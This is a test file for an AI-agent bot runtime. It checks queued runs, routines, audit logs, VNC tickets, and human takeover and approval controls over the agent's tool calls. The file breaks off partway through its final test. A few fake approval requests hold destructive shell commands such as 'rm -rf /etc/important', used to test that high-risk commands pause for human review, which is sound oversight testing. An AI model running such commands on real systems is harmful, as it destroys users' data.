import { afterEach, describe, expect, spyOn, test } from "bun:test";
import * as fs from "node:fs/promises";
import * as os from "node:os";
import * as path from "node:path";
import type { BotApproval, BotEvent } from "./protocol";
import { BotEventBus, BotRuntime, buildBotIdentityPrompt } from "./runtime";
import { buildSafeTarGz } from "./safe-tar";
import { RoutineScheduler } from "./scheduler";
import { BotHostServer } from "./server";
import type { BotStore } from "./store";
import { BotStore as SqliteBotStore } from "./store";
import { mergeMcpJsonStrings, sanitizeSeedMcpJson, startSupervisor } from "./supervisor";
import { type ExecSession, SupervisorClient, type SupervisorContainer } from "./supervisor-client";

interface PromptFrame {
	type?: string;
	id?: string;
	message?: string;
	value?: string;
	cancelled?: boolean;
}

interface FakeExecSession extends ExecSession {
	readonly botId: string;
	readonly sent: PromptFrame[];
	closed: boolean;
	emit(frame: unknown): void;
}

interface Fixture {
	store: BotStore;
	runtime: BotRuntime;
	supervisor: FakeSupervisor;
	events: BotEventBus;
	emitted: BotEvent[];
}

class FakeSupervisor {
	readonly prompts: string[] = [];
	readonly gates: Promise<void>[] = [];
	readonly aborts: string[] = [];
	readonly sessions: FakeExecSession[] = [];
	readonly sent: Array<{ botId: string; frame: PromptFrame }> = [];
	readonly commands: Array<{ botId: string; args: string[]; stdin?: string }> = [];
	readonly fileReads: Array<{ botId: string; path: string }> = [];
	readonly fileWrites: Array<{ botId: string; path: string; content: Uint8Array }> = [];
	readonly messageIds: string[] = [];
	readonly nextReplies: string[] = [];
	readonly routineTokens: string[] = [];
	connectError: Error | null = null;
	active = 0;
	maxActive = 0;

	containerProfile: "desktop" | "headless" = "desktop";
	containerState: SupervisorContainer["state"] = "running";
	readonly recreatedCalls: Array<{
		botId: string;
		pull: boolean;
		profile?: string;
		cpus?: number;
		memoryMb?: number;
	}> = [];

	async getContainer(): Promise<SupervisorContainer> {
		return {
			id: "container",
			name: "omp-bot-test",
			state: this.containerState,
			ip: this.containerState === "running" ? "127.0.0.1" : null,
			profile: this.containerProfile,
		};
	}

	async stopContainer(botId: string): Promise<SupervisorContainer> {
		this.commands.push({ botId, args: ["stop-container"] });
		this.containerState = "stopped";
		return await this.getContainer();
	}

	async startContainer(botId: string): Promise<SupervisorContainer> {
		this.commands.push({ botId, args: ["start-container"] });
		this.containerState = "running";
		return await this.getContainer();
	}

	async restartContainer(botId: string): Promise<SupervisorContainer> {
		this.commands.push({ botId, args: ["restart-container"] });
		this.containerState = "running";
		return await this.getContainer();
	}

	async recreateContainer(
		bot: {
			id: string;
			containerProfile?: "desktop" | "headless";
			containerCpus?: number;
			containerMemoryMb?: number;
		},
		options?: { pull?: boolean },
	): Promise<SupervisorContainer> {
		this.recreatedCalls.push({
			botId: bot.id,
			pull: options?.pull === true,
			profile: bot.containerProfile,
			cpus: bot.containerCpus,
			memoryMb: bot.containerMemoryMb,
		});
		this.containerProfile = bot.containerProfile ?? "desktop";
		this.containerState = "running";
		return await this.getContainer();
	}

	async getContainerStats(botId: string) {
		return {
			botId,
			state: this.containerState,
			profile: this.containerProfile,
			image: `ghcr.io/nornzach/omp-bot-${this.containerProfile}:latest`,
			cpuPercent: 1.5,
			memoryUsageMb: 96,
			memoryLimitMb: 1024,
			memoryPercent: 9.4,
			pids: 12,
			uptimeSec: 120,
			collectedAt: Date.now(),
		};
	}

	async command(
		botId: string,
		args: string[],
		stdin?: string,
	): Promise<{ stdout: string; stderr: string; exitCode: number }> {
		this.commands.push({ botId, args, stdin });
		return { stdout: "", stderr: "", exitCode: 0 };
	}

	async readFile(botId: string, path: string): Promise<Uint8Array> {
		this.fileReads.push({ botId, path });
		return new TextEncoder().encode("file contents");
	}

	async writeFile(botId: string, path: string, content: Uint8Array): Promise<void> {
		this.fileWrites.push({ botId, path, content });
	}

	async deleteContainer(botId: string): Promise<void> {
		this.commands.push({ botId, args: ["delete-container"] });
	}

	async connectExec(
		bot: { id: string },
		routineToken: string,
		onMessage: (frame: unknown) => void,
		onClose: () => void,
	): Promise<ExecSession> {
		if (this.connectError) throw this.connectError;
		this.routineTokens.push(routineToken);
		let sessionSeq = 1;
		let currentSessionFile = `/data/.omp/agent/sessions/${bot.id}-s${sessionSeq}.jsonl`;
		const session: FakeExecSession = {
			botId: bot.id,
			sent: [],
			closed: false,
			send: (frame: object) => {
				const prompt = frame as PromptFrame & { sessionPath?: string };
				session.sent.push(prompt);
				this.sent.push({ botId: bot.id, frame: prompt });
				if (prompt.type === "abort") {
					this.aborts.push(prompt.id ?? "");
					return;
				}
				if (prompt.type === "btw" && prompt.id) {
					queueMicrotask(() =>
						onMessage({
							type: "response",
							id: prompt.id,
							command: "btw",
							success: false,
							error: "btw not mocked in test",
						}),
					);
					return;
				}
				if (
					(prompt.type === "get_session_stats" ||
						prompt.type === "get_state" ||
						prompt.type === "switch_session" ||
						prompt.type === "new_session" ||
						prompt.type === "set_model") &&
					prompt.id
				) {
					if (prompt.type === "new_session") {
						sessionSeq += 1;
						currentSessionFile = `/data/.omp/agent/sessions/${bot.id}-s${sessionSeq}.jsonl`;
					} else if (prompt.type === "switch_session" && typeof prompt.sessionPath === "string") {
						currentSessionFile = prompt.sessionPath;
					}
					const data = prompt.type === "get_state" ? { sessionFile: currentSessionFile } : {};
					queueMicrotask(() => onMessage({ type: "response", id: prompt.id, success: true, data }));
					return;
				}
				if (prompt.type !== "prompt" || !prompt.message) return;
				this.prompts.push(prompt.message);
				this.active++;
				this.maxActive = Math.max(this.maxActive, this.active);
				const gate = this.gates.shift() ?? Promise.resolve();
				void gate.then(() => {
					const id = this.messageIds.shift();
					const text = this.nextReplies.shift() ?? `reply:${prompt.message}`;
					onMessage({
						type: "message_end",
						message: {
							...(id ? { id } : {}),
							role: "assistant",
							content: [{ type: "text", text }],
						},
					});
					onMessage({ type: "prompt_result", id: prompt.id, status: "completed" });
					this.active--;
				});
			},
			close: () => {
				if (session.closed) return;
				session.closed = true;
				onClose();
			},
			emit: frame => onMessage(frame),
		};
		this.sessions.push(session);
		queueMicrotask(() => session.emit({ type: "ready" }));
		return session;
	}
}

const cleanups: Array<() => Promise<void>> = [];

afterEach(async () => {
	for (const cleanup of cleanups.splice(0)) await cleanup();
});

async function fixture(options?: {
	maxRunRetries?: number;
	retryBaseDelayMs?: number;
	maxCachedSessions?: number;
	maxConcurrentBoots?: number;
	maxTotalBots?: number;
	ephemeralRetireGraceMs?: number;
	swarmCoalesceMs?: number;
}): Promise<Fixture> {
	const dir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-bot-runtime-"));
	const store = new SqliteBotStore(path.join(dir, "bot.db"));
	const supervisor = new FakeSupervisor();
	const events = new BotEventBus();
	const emitted: BotEvent[] = [];
	const unsubscribe = events.subscribe(event => emitted.push(event));
	const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, options);
	cleanups.push(async () => {
		runtime.dispose();
		unsubscribe();
		store.close();
		await fs.rm(dir, { recursive: true, force: true });
	});
	return { store, runtime, supervisor, events, emitted };
}

async function waitFor(predicate: () => boolean): Promise<void> {
	for (let attempt = 0; attempt < 100; attempt++) {
		if (predicate()) return;
		await Bun.sleep(10);
	}
	throw new Error("Timed out waiting for bot runtime.");
}

async function requestApproval(fixture: Fixture, requestId = "approval-request"): Promise<BotApproval> {
	await waitFor(() => fixture.supervisor.prompts.length > 0 && fixture.supervisor.sessions.length > 0);
	const session = fixture.supervisor.sessions.at(-1);
	if (!session) throw new Error("Bot exec session was not opened.");
	session.emit({
		type: "extension_ui_request",
		id: requestId,
		method: "select",
		title: "Allow tool: bash\nsudo rm -rf /var/tmp/test",
		options: ["Approve", "Deny"],
	});
	await waitFor(() => fixture.store.listApprovals().some(approval => approval.state === "pending"));
	const approval = fixture.store.listApprovals().find(approval => approval.state === "pending");
	if (!approval) throw new Error("Bot approval was not created.");
	return approval;
}

describe("BotRuntime", () => {
	test("interactive messages return immediately and execute one at a time", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Queue Bot" });
		const firstGate = Promise.withResolvers<void>();
		const secondGate = Promise.withResolvers<void>();
		supervisor.gates.push(firstGate.promise, secondGate.promise);

		const first = await runtime.sendMessage(bot.id, "first");
		const second = await runtime.sendMessage(bot.id, "second");
		expect(first.state).toBe("queued");
		expect(second.state).toBe("queued");
		await waitFor(() => supervisor.prompts.length === 1);
		expect(supervisor.active).toBe(1);

		firstGate.resolve();
		await waitFor(() => supervisor.prompts.length === 2);
		expect(supervisor.maxActive).toBe(1);
		secondGate.resolve();
		await waitFor(
			() => store.getRun(first.id)?.state === "succeeded" && store.getRun(second.id)?.state === "succeeded",
		);
		expect(store.listMessages(bot.id).map(message => message.content)).toEqual([
			"first",
			"reply:first",
			"second",
			"reply:second",
		]);
	});

	test("a routine that overlaps active work is skipped instead of queued", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Routine Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		await runtime.sendMessage(bot.id, "busy");
		await waitFor(() => supervisor.prompts.length === 1);
		const routine = store.createRoutine(
			{
				botId: bot.id,
				name: "Overlap",
				prompt: "routine work",
				schedule: { kind: "interval", everyMs: 60_000, anchor: Date.now() },
			},
			Date.now() + 60_000,
		);

		const skipped = await runtime.runRoutine(routine);
		expect(skipped.state).toBe("skipped_overlap");
		expect(supervisor.prompts).toEqual(["busy"]);
		gate.resolve();
		await waitFor(() => store.listRuns(bot.id).every(run => run.state !== "running"));
	});

	test("takeover cancels active and queued work, denies approvals, and aborts the engine", async () => {
		const ctx = await fixture();
		const { store, runtime, supervisor, emitted } = ctx;
		const bot = store.createBot({ name: "Takeover Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const active = await runtime.sendMessage(bot.id, "active");
		const queued = await runtime.sendMessage(bot.id, "queued");
		const approval = await requestApproval(ctx);

		const computer = await runtime.takeover(bot.id);
		expect(computer.takeover).toBe(true);
		expect(store.getRun(active.id)?.state).toBe("cancelled");
		expect(store.getRun(queued.id)?.state).toBe("cancelled");
		expect(store.getApproval(approval.id)?.state).toBe("denied");
		expect(supervisor.aborts).toHaveLength(1);
		expect(
			emitted.some(
				event =>
					event.type === "approval.resolved" &&
					event.approval.id === approval.id &&
					event.approval.state === "denied",
			),
		).toBe(true);
		expect(store.listAudit(bot.id).some(entry => entry.runId === active.id && entry.decision === "deny")).toBe(true);
		gate.resolve();
		await waitFor(() => supervisor.active === 0);
	});

	test("cancelRun denies pending approvals and emits resolution and audit events", async () => {
		const ctx = await fixture();
		const { store, runtime, supervisor, emitted } = ctx;
		const bot = store.createBot({ name: "Cancel Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "needs approval");
		const approval = await requestApproval(ctx);

		await runtime.cancelRun(run.id);

		expect(store.getRun(run.id)?.state).toBe("cancelled");
		expect(store.getApproval(approval.id)?.state).toBe("denied");
		expect(store.getApproval(approval.id)?.resolvedAt).not.toBeNull();
		expect(
			emitted.some(
				event =>
					event.type === "approval.resolved" &&
					event.approval.id === approval.id &&
					event.approval.state === "denied",
			),
		).toBe(true);
		const audit = store.listAudit(bot.id).find(entry => entry.runId === run.id && entry.decision === "deny");
		expect(audit).toBeDefined();
		expect(emitted.some(event => event.type === "audit.created" && event.entry.id === audit?.id)).toBe(true);
		await waitFor(() =>
			supervisor.sent.some(
				({ frame }) =>
					frame.type === "extension_ui_response" && frame.id === "approval-request" && frame.value === "Deny",
			),
		);
		gate.resolve();
		await waitFor(() => supervisor.active === 0);
	});

	test("session close denies pending approvals without responding on the closed session", async () => {
		const ctx = await fixture();
		const { store, runtime, supervisor, emitted } = ctx;
		const bot = store.createBot({ name: "Disconnect Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "needs approval");
		const approval = await requestApproval(ctx);
		const session = supervisor.sessions[0];
		if (!session) throw new Error("Bot exec session was not opened.");

		session.close();

		await waitFor(
			() => store.getApproval(approval.id)?.state === "denied" && store.getRun(run.id)?.state === "failed",
		);
		expect(
			supervisor.sent.filter(
				({ frame }) => frame.type === "extension_ui_response" && frame.id === "approval-request",
			),
		).toHaveLength(0);
		expect(emitted.some(event => event.type === "approval.resolved" && event.approval.id === approval.id)).toBe(true);
		expect(store.listAudit(bot.id).some(entry => entry.runId === run.id && entry.decision === "deny")).toBe(true);
		gate.resolve();
		await waitFor(() => supervisor.active === 0);
	});

	test("deleteBot resolves pending approvals before removing bot data", async () => {
		const ctx = await fixture();
		const { store, runtime, supervisor, emitted } = ctx;
		const bot = store.createBot({ name: "Delete Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "needs approval");
		const approval = await requestApproval(ctx);

		await runtime.deleteBot(bot.id);

		expect(store.getBot(bot.id)).toBeNull();
		expect(store.getApproval(approval.id)).toBeNull();
		expect(supervisor.sessions[0]?.closed).toBe(true);
		expect(
			emitted.some(
				event =>
					event.type === "approval.resolved" &&
					event.approval.id === approval.id &&
					event.approval.state === "denied",
			),
		).toBe(true);
		expect(
			emitted.some(
				event =>
					event.type === "audit.created" &&
					event.entry.botId === bot.id &&
					event.entry.runId === run.id &&
					event.entry.decision === "deny",
			),
		).toBe(true);
		gate.resolve();
		await waitFor(() => supervisor.active === 0);
	});

	test("reconcile denies persisted approvals for interrupted, terminal, and orphaned runs", async () => {
		const { store, supervisor } = await fixture();
		const bot = store.createBot({ name: "Restart Bot" });
		const queued = store.createRun(bot.id, "message");
		const running = store.updateRun(store.createRun(bot.id, "message").id, {
			state: "running",
			startedAt: Date.now(),
		});
		const terminal = store.updateRun(store.createRun(bot.id, "message").id, {
			state: "succeeded",
			endedAt: Date.now(),
		});
		if (!running || !terminal) throw new Error("Could not create restart fixtures.");
		const approvals = [
			store.createApproval(bot.id, queued.id, "queued tool", "queued", ["Approve", "Deny"]),
			store.createApproval(bot.id, running.id, "running tool", "running", ["Approve", "Deny"]),
			store.createApproval(bot.id, terminal.id, "terminal tool", "terminal", ["Approve", "Deny"]),
			store.createApproval(bot.id, "missing-run", "orphan tool", "orphan", ["Approve", "Deny"]),
		];
		const events = new BotEventBus();
		const emitted: BotEvent[] = [];
		events.subscribe(event => emitted.push(event));
		const restarted = new BotRuntime(store, supervisor as unknown as SupervisorClient, events);

		await restarted.reconcile();

		expect(store.getRun(queued.id)?.state).toBe("failed");
		expect(store.getRun(running.id)?.state).toBe("failed");
		expect(store.getRun(terminal.id)?.state).toBe("succeeded");
		for (const approval of approvals) {
			expect(store.getApproval(approval.id)?.state).toBe("denied");
			expect(emitted.some(event => event.type === "approval.resolved" && event.approval.id === approval.id)).toBe(
				true,
			);
		}
		expect(store.listAudit(bot.id).filter(entry => entry.decision === "deny")).toHaveLength(approvals.length);
	});

	test("records audits for bot, file, clipboard, terminal, takeover, and release actions", async () => {
		const { store, runtime, supervisor, emitted } = await fixture();
		const bot = await runtime.createBot({ name: "Audit Bot", containerProfile: "desktop", computerEnabled: true });

		await runtime.readFile(bot.id, "notes.txt");
		await runtime.writeFile(bot.id, "notes.txt", new TextEncoder().encode("updated"));
		await runtime.runTerminal(bot.id, "printf audit");
		await runtime.readClipboard(bot.id);
		await runtime.writeClipboard(bot.id, "clipboard");
		await runtime.takeover(bot.id);
		await runtime.release(bot.id);

		const expectedActions = [
			"bot.create",
			"file.read",
			"file.write",
			"terminal.command",
			"clipboard.read",
			"clipboard.write",
			"bot.takeover",
			"bot.release",
		];
		expect(store.listAudit(bot.id).map(entry => entry.action)).toEqual(expect.arrayContaining(expectedActions));
		expect(emitted.filter(event => event.type === "audit.created").map(event => event.entry.action)).toEqual(
			expect.arrayContaining(expectedActions),
		);
		expect(store.listAudit(bot.id).find(entry => entry.action === "file.read")?.detail).toBe(
			"/data/workspace/notes.txt",
		);
		expect(store.listAudit(bot.id).find(entry => entry.action === "terminal.command")?.detail).toBe("printf audit");
		expect(supervisor.fileWrites[0]?.path).toBe("/data/workspace/notes.txt");

		await runtime.deleteBot(bot.id);
		expect(
			emitted.some(
				event =>
					event.type === "audit.created" && event.entry.action === "bot.delete" && event.entry.botId === bot.id,
			),
		).toBe(true);
	});

	test("routine proposals persist until confirmation and then create the routine in strict ask mode", async () => {
		const { store, runtime, supervisor, emitted } = await fixture();
		const bot = store.createBot({ name: "Proposal Bot", approvalMode: "ask" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Every day at 09:00, summarize my inbox.");
		await waitFor(() => supervisor.routineTokens.length === 1);
		const token = supervisor.routineTokens[0]!;

		expect(runtime.listRoutinesForToken(token).routines).toEqual([]);
		const proposal = await runtime.proposeRoutine(token, {
			action: "create",
			instructions: "Summarize my inbox.",
			schedule_type: "daily",
			time: "09:00",
			timezone: "UTC",
		});
		expect(proposal.state).toBe("pending");
		expect(store.listRoutines(bot.id)).toEqual([]);

		const applied = await runtime.resolveRoutineProposal(proposal.id, true);
		expect(applied?.state).toBe("applied");
		const routine = store.listRoutines(bot.id)[0];
		expect(routine).toMatchObject({
			botId: bot.id,
			name: "Summarize my inbox.",
			prompt: "Summarize my inbox.",
			schedule: { kind: "cron", expr: "0 9 * * *", tz: "UTC" },
			enabled: true,
		});
		expect(
			emitted.some(
				event =>
					event.type === "routineProposal.updated" &&
					event.proposal.id === proposal.id &&
					event.proposal.state === "applied",
			),
		).toBe(true);
		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("denying a routine proposal leaves the routine list unchanged in strict ask mode", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Deny Bot", approvalMode: "ask" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Schedule a check.");
		await waitFor(() => supervisor.routineTokens.length === 1);
		const proposal = await runtime.proposeRoutine(supervisor.routineTokens[0]!, {
			action: "create",
			instructions: "Check the inbox.",
			schedule_type: "interval",
			every_minutes: 60,
		});

		const denied = await runtime.resolveRoutineProposal(proposal.id, false);
		expect(denied?.state).toBe("denied");
		expect(store.listRoutines(bot.id)).toEqual([]);
		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("a stale routine update proposal fails instead of overwriting a newer revision in strict ask mode", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Stale Bot", approvalMode: "ask" });
		const routine = store.createRoutine(
			{
				botId: bot.id,
				name: "Daily check",
				prompt: "Check the inbox.",
				schedule: { kind: "interval", everyMs: 60_000, anchor: Date.now() },
			},
			Date.now() + 60_000,
		);
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Change the daily check.");
		await waitFor(() => supervisor.routineTokens.length === 1);
		const proposal = await runtime.proposeRoutine(supervisor.routineTokens[0]!, {
			action: "update",
			routine_id: routine.id,
			instructions: "Check the inbox and calendar.",
		});
		store.updateRoutine(routine.id, { prompt: "A newer instruction from another edit." });

		const failed = await runtime.resolveRoutineProposal(proposal.id, true);
		expect(failed).toMatchObject({ state: "failed", error: "The routine changed after this proposal was created." });
		expect(store.getRoutine(routine.id)?.prompt).toBe("A newer instruction from another edit.");
		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("VNC tickets require takeover and are revoked on release", async () => {
		const { store, runtime } = await fixture();
		const bot = store.createBot({ name: "VNC Bot" });
		store.setComputer({
			botId: bot.id,
			state: "running",
			containerId: "container-1",
			ip: "127.0.0.1",
			takeover: false,
		});
		expect(() => runtime.issueVncTicket(bot.id)).toThrow("Take control");

		await runtime.takeover(bot.id);
		const ticket = runtime.issueVncTicket(bot.id);
		expect(runtime.resolveVncTicket(ticket)).toBe(bot.id);
		await runtime.release(bot.id);
		expect(runtime.resolveVncTicket(ticket)).toBeNull();
	});

	test("VNC tickets expire after two minutes and remain bound to their bot", async () => {
		const { store, runtime } = await fixture();
		const bot = store.createBot({ name: "Expiring VNC Bot" });
		const other = store.createBot({ name: "Other VNC Bot" });
		store.setComputer({
			botId: bot.id,
			state: "running",
			containerId: "container-1",
			ip: "127.0.0.1",
			takeover: true,
		});
		store.setComputer({
			botId: other.id,
			state: "running",
			containerId: "container-2",
			ip: "127.0.0.2",
			takeover: true,
		});
		const now = spyOn(Date, "now").mockReturnValue(1_000);
		try {
			const ticket = runtime.issueVncTicket(bot.id);
			expect(runtime.resolveVncTicket(ticket)).toBe(bot.id);
			expect(runtime.resolveVncTicket(ticket)).not.toBe(other.id);
			now.mockReturnValue(121_000);
			expect(runtime.resolveVncTicket(ticket)).toBeNull();
		} finally {
			now.mockRestore();
		}
	});

	test("assistant message deduplication is scoped to each run", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Message Bot" });
		supervisor.messageIds.push("shared-message", "shared-message");

		const first = await runtime.sendMessage(bot.id, "first");
		await waitFor(() => store.getRun(first.id)?.state === "succeeded");
		const second = await runtime.sendMessage(bot.id, "second");
		await waitFor(() => store.getRun(second.id)?.state === "succeeded");

		expect(
			store
				.listMessages(bot.id)
				.filter(message => message.role === "assistant")
				.map(message => message.content),
		).toEqual(["reply:first", "reply:second"]);
	});

	test("registers computer host tools on ready and enforces refusal-based takeover when preserveActiveRun is true", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Computer Tool Bot", computerEnabled: true });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);

		const run = await runtime.sendMessage(bot.id, "inspect desktop");
		await waitFor(() => supervisor.prompts.length === 1);
		const session = supervisor.sessions[0]!;

		// Verify set_host_tools was sent before prompt
		const setToolsFrame = session.sent.find(frame => frame.type === "set_host_tools") as
			| { type: string; tools?: Array<{ name: string }> }
			| undefined;
		expect(setToolsFrame?.tools?.some(t => t.name === "computer_click")).toBe(true);
		expect(setToolsFrame?.tools?.some(t => t.name === "computer_screenshot")).toBe(true);

		// Normal click succeeds
		session.emit({
			type: "host_tool_call",
			id: "call-1",
			toolName: "computer_click",
			arguments: { x: 100, y: 200 },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "call-1"));
		const okResult = session.sent.find(f => f.type === "host_tool_result" && f.id === "call-1") as {
			isError?: boolean;
		};
		expect(okResult.isError).toBeUndefined();

		// Non-destructive takeover keeps run active but refuses mutating click
		const computer = await runtime.takeover(bot.id, { preserveActiveRun: true });
		expect(computer.takeover).toBe(true);
		expect(computer.controlState).toBe("human");
		expect(store.getRun(run.id)?.state).toBe("running");

		session.emit({
			type: "host_tool_call",
			id: "call-2",
			toolName: "computer_click",
			arguments: { x: 100, y: 200 },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "call-2"));
		const refused = session.sent.find(f => f.type === "host_tool_result" && f.id === "call-2") as {
			isError?: boolean;
			result?: { content?: Array<{ text?: string }> };
		};
		expect(refused.isError).toBe(true);
		expect(refused.result?.content?.[0]?.text).toContain("Takeover");

		await runtime.release(bot.id);
		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("supports remote team delegation, memory, and show_view host tools", async () => {
		const { store, runtime, supervisor } = await fixture();
		const chief = store.createBot({ name: "Chief" });
		const worker = store.createBot({ name: "Specialist" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);

		const run = await runtime.sendMessage(chief.id, "orchestrate");
		await waitFor(() => supervisor.prompts.length === 1);
		const session = supervisor.sessions[0]!;

		session.emit({
			type: "host_tool_call",
			id: "mem-1",
			toolName: "bot_remember",
			arguments: { text: "Deploy target is eu-west-1" },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "mem-1"));

		session.emit({
			type: "host_tool_call",
			id: "mem-2",
			toolName: "bot_recall",
			arguments: { query: "eu-west-1" },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "mem-2"));
		const recalled = session.sent.find(f => f.type === "host_tool_result" && f.id === "mem-2") as {
			result?: { content?: Array<{ text?: string }> };
		};
		expect(recalled.result?.content?.[0]?.text).toContain("eu-west-1");

		session.emit({
			type: "host_tool_call",
			id: "del-1",
			toolName: "delegate_work",
			arguments: { to: worker.name, goal: "check build" },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "del-1"));
		const delegated = session.sent.find(f => f.type === "host_tool_result" && f.id === "del-1") as {
			result?: { content?: Array<{ text?: string }> };
		};
		expect(delegated.result?.content?.[0]?.text).toContain("#W1");
		expect(store.listDelegations()[0]?.state).toBe("done");

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("smart-auto default auto-applies routines with undo and only pauses high-risk tool approvals", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Smooth Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Create a routine and check time.");
		await waitFor(() => supervisor.routineTokens.length === 1 && supervisor.sessions.length === 1);
		const token = supervisor.routineTokens[0]!;
		const session = supervisor.sessions[0]!;

		// Routine auto-applies immediately under default smart-auto policy
		const created = await runtime.proposeRoutine(token, {
			action: "create",
			name: "System Time",
			instructions: "Report system time.",
			schedule_type: "interval",
			every_minutes: 5,
		});
		expect(created.state).toBe("applied");
		expect(created.autoApplied).toBe(true);
		expect(store.listRoutines(bot.id)).toHaveLength(1);

		// Undo cleanly removes the created routine
		const reverted = await runtime.undoRoutineProposal(created.id);
		expect(reverted?.state).toBe("reverted");
		expect(store.listRoutines(bot.id)).toHaveLength(0);

		// Low-risk bash command auto-approves without creating a pending BotApproval
		session.emit({
			type: "extension_ui_request",
			id: "safe-req",
			method: "select",
			title: "Allow tool: bash\ndate '+%Y-%m-%d %H:%M:%S'",
			options: ["Approve Once", "Deny"],
		});
		await waitFor(() =>
			session.sent.some(frame => frame.type === "extension_ui_response" && frame.id === "safe-req"),
		);
		expect(store.listApprovals(bot.id)).toHaveLength(0);

		// High-risk bash command pauses and records riskReason
		session.emit({
			type: "extension_ui_request",
			id: "risk-req",
			method: "select",
			title: "Allow tool: bash\nrm -rf /etc/important",
			options: ["Approve Once", "Deny"],
		});
		await waitFor(() => store.listApprovals(bot.id).some(a => a.state === "pending"));
		const highRisk = store.listApprovals(bot.id).find(a => a.state === "pending");
		expect(highRisk?.riskReason).toBe("destructive_delete");
		await runtime.resolveApproval(highRisk!.id, false);

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("auto-applied run_now queues instead of skipping overlap, and active policy changes recycle session after drain", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Queue Bot" });
		const routine = store.createRoutine(
			{
				botId: bot.id,
				name: "Status Ping",
				prompt: "Send status ping.",
				schedule: { kind: "interval", everyMs: 300_000, anchor: Date.now() },
			},
			Date.now() + 300_000,
		);
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Trigger routine now");
		await waitFor(() => supervisor.routineTokens.length === 1 && supervisor.sessions.length === 1);
		const token = supervisor.routineTokens[0]!;
		const firstSession = supervisor.sessions[0]!;

		// Auto-applying run_now during an active run must queue (not skipped_overlap)
		const triggered = await runtime.proposeRoutine(token, {
			action: "run_now",
			routine_id: routine.id,
		});
		expect(triggered.state).toBe("applied");
		const queuedRoutineRun = store.listRuns(bot.id).find(r => r.routineId === routine.id);
		expect(queuedRoutineRun?.state).toBe("queued");

		// Changing global default approval mode while active must NOT kill the in-flight session,
		// but MUST recycle it after the current run finishes so the next run picks up the new policy.
		runtime.updateWorkspaceSettings({ defaultApprovalMode: "ask" });
		expect(firstSession.closed).toBe(false);

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
		await waitFor(() => store.getRun(queuedRoutineRun!.id)?.state === "succeeded");
		expect(firstSession.closed).toBe(true);
		expect(supervisor.sessions.length).toBeGreaterThanOrEqual(2);
	});

	test("undoRoutineProposal rejects stale undo after manual edit and disables expired once routines on restore", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Undo Guard Bot" });
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Manage routines");
		await waitFor(() => supervisor.routineTokens.length === 1);
		const token = supervisor.routineTokens[0]!;

		// Create routine, then edit it >1s later -> undo must refuse
		const created = await runtime.proposeRoutine(token, {
			action: "create",
			name: "Editable Routine",
			instructions: "First version",
			schedule_type: "interval",
			every_minutes: 5,
		});
		expect(created.state).toBe("applied");
		const nowSpy = spyOn(Date, "now").mockReturnValue((created.resolvedAt ?? created.createdAt) + 5_000);
		try {
			store.updateRoutine(created.resultRoutineId!, { prompt: "User edited prompt" });
			await expect(runtime.undoRoutineProposal(created.id)).rejects.toThrow("modified");
		} finally {
			nowSpy.mockRestore();
		}

		// Delete a one-shot routine whose fire time then passes -> undo restores it disabled
		const fireAt = Date.now() + 2_000;
		const onceRoutine = store.createRoutine(
			{
				botId: bot.id,
				name: "One-Shot Reminder",
				prompt: "Remind me",
				schedule: { kind: "once", at: fireAt },
				enabled: true,
			},
			fireAt,
		);
		const deleted = await runtime.proposeRoutine(token, {
			action: "delete",
			routine_id: onceRoutine.id,
		});
		expect(deleted.state).toBe("applied");
		expect(store.getRoutine(onceRoutine.id)).toBeNull();

		const laterSpy = spyOn(Date, "now").mockReturnValue(fireAt + 60_000);
		try {
			const reverted = await runtime.undoRoutineProposal(deleted.id);
